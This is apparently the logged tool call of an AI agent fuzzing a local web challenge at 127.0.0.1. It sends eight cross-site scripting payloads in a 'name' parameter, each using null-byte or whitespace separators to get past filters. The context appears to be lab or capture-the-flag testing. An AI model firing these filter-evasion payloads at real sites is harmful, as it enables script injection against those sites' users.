# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"Failed","max-requests":8,"packet":"GET /page?name={{params(payload)}} HTTP/1.1\r\nHost: 127.0.0.1:32816\r\n\r\n","variables":{"payload":["%3C%00img%20src=x%20onerror=alert('XSS')\u003e","%3C%00script\u003ealert('XSS')\u003c/script\u003e","%3Cimg%00%20src=x%20onerror=alert('XSS')\u003e","%3Cimg/src=x/onerror=alert('XSS')\u003e","%3Cimg\tsrc=x\tonerror=alert('XSS')\u003e","%3C\nimg\nsrc=x\nonerror=alert('XSS')\u003e","%3Cscript%0A\u003ealert('XSS')\u003c/script\u003e","%3Cimg%0Csrc=x%0Conerror=alert('XSS')\u003e"]}},"identifier":"xss_nullbyte_separator"}
```

